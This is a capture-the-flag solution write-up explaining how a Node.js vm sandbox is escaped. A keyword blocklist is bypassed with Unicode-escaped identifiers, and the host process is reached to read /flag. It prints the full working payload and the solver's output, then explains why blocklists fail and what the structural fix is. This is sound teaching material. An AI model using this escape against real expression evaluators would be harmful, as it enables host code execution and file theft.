# paperdesk expressions — solution

```
rectf26{js_1d3nt1f13rs_h4v3_3sc4p3s}
```

## 1. The two facts that break it

Node's documentation says it plainly: *"The vm module is not a security
mechanism. Do not use it to run untrusted code."* That is fact one.

Fact two is older than Node: a JavaScript **identifier** may be written with
Unicode escapes. `constr\u0075ctor` and `constructor` are the same identifier
after parsing, but the raw text of the request contains neither `constructor`
nor `process` — so a `src.includes(...)` blocklist never sees them.

## 2. The payload

```js
this.constr\u0075ctor.constr\u0075ctor('return pr\u006fcess')()
    .mainModule.req\u0075ire('fs')
    .readFileSync('/fl'+'ag','utf8')
```

Why each step works:

* inside `vm.runInNewContext`, `this` is the *context's* global object, so
  `this.constructor` is the context's `Object` function;
* `Object.constructor` is `Function`, and that `Function` belongs to the host
  realm, so the code it compiles runs with host privileges — this is the
  classic context escape;
* `Function('return process')()` yields the real `process` object;
* `process.mainModule` is the entry module, so `.require('fs')` gives a real
  `fs`, and `/flag` is readable.

The filename is assembled as `'/fl' + 'ag'` because `flag` is on the blocklist;
the same trick works for any banned literal.

## 3. Run it

```
$ python3 solution/solve.py
[*] payload: this.constr\u0075ctor.constr\u0075ctor('return pr\u006fcess')().mainModule.req\u0075ire('fs').readFileSync('/fl'+'ag','utf8')
paperdesk expressions 2.0 (sandboxed)
One expression per line.
> rectf26{js_1d3nt1f13rs_h4v3_3sc4p3s}
```

## 4. Why this cannot be fixed with a better blocklist

You would have to ban every spelling of every identifier, including escaped
forms (`constr\u0075ctor`), computed forms (`this['constr'+'uctor']`) and
property lookups through `Reflect`. The structural fix is a real boundary: a
separate process (or a V8 isolate with no host objects) for evaluation, not a
`vm` context in the daemon's own process.

## References

* Node.js documentation, `vm`: *"The vm module is not a security mechanism"*:
  <https://nodejs.org/api/vm.html>
* ECMAScript language specification, *Identifier Names and Identifiers* —
  Unicode escape sequences inside identifiers:
  <https://tc39.es/ecma262/multipage/ecmascript-language-lexical-grammar.html#sec-identifiers>
* Known `vm` context escapes, including the `this.constructor.constructor`
  route this challenge uses:
  <https://github.com/patriksimek/vm2/issues> (see the vm2 advisories, e.g.
  CVE-2023-37466 / CVE-2023-32314, for the same class of break-out)
* CVE-2023-37466 — vm2 sandbox escape, the real-world version of this bug:
  <https://nvd.nist.gov/vuln/detail/CVE-2023-37466>
* OWASP, *Server-side JavaScript injection*:
  <https://owasp.org/www-community/attacks/Code_Injection>
